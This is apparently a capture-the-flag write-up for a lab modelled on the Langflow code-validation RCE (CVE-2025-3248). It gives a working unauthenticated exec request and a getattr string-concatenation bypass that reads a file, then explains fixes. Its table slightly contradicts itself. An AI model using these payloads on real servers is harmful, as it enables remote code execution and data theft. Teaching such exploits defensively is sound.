# flowbench — solution

```
rectf26{c0d3_v4l1d4t10n_15_st1ll_exec}
```

## 1. An endpoint that runs your code, with no login

```bash
curl -s -X POST http://host:8107/api/v1/validate/code \
     -H 'Content-Type: application/json' \
     -d '{"code":"print(1+1)"}'
{"valid": true, "output": "2\n"}
```

The editor needs to show component output, so validation compiles the source and
`exec`s it in the server process. That is what upstream did too: the route
existed before the auth dependency and never received it (CVE-2025-3248), which
is why the advisory is a 9.8.

## 2. The filter is a substring list

```
[*] naive read -> disallowed token(s): open(
```

`open(` is banned. String concatenation is not:

```python
print(getattr(__builtins__, "op" + "en")("/opt/flowbench/flag").read())
```

```
{"valid": true, "output": "rectf26{c0d3_v4l1d4t10n_15_st1ll_exec}\n"}
```

## 3. Why both bugs matter

Neither half is exploitable alone:

| only one bug | outcome |
|--------------|---------|
| blocked by auth, no filter | safe: only authors reach the compiler, and they are trusted |
| filter, no auth | still fatal: a blocklist is not a sandbox — `__subclasses__`, `breakpoint()`, `help()`, decorators and `getattr` all defeat string matching |
| both | this challenge |

The real fix upstream was to require authentication. The *right* fix is not to
execute user code to validate it: parse it (`ast.parse`) and check the shape,
without running anything. A compiler is not a security boundary; even a
`compile()` + `exec()` in a subprocess with no filesystem access beats a regex.

Note also that "internal network" is not a control. A port reachable from the
internal network is reachable from anything that gets a foothold there, which is
exactly how this class of bug turns into a pivot.

## 4. Reproducing

```bash
docker compose up -d --build      # or: ./solution/run.sh
python3 solution/solve.py
```

## References

* NVD, CVE-2025-3248 (Langflow /api/v1/validate/code, CVSS 9.8):
  <https://nvd.nist.gov/vuln/detail/CVE-2025-3248>
* CVE.org record: <https://www.cve.org/CVERecord?id=CVE-2025-3248>
* Zscaler ThreatLabz analysis: <https://www.zscaler.com/blogs/security-research/cve-2025-3248-rce-vulnerability-langflow>
* CWE-95, *Improper Neutralization of Directives in Dynamically Evaluated Code*:
  <https://cwe.mitre.org/data/definitions/95.html>
* Python docs, `ast.parse` as the safe alternative to `exec`:
  <https://docs.python.org/3/library/ast.html>
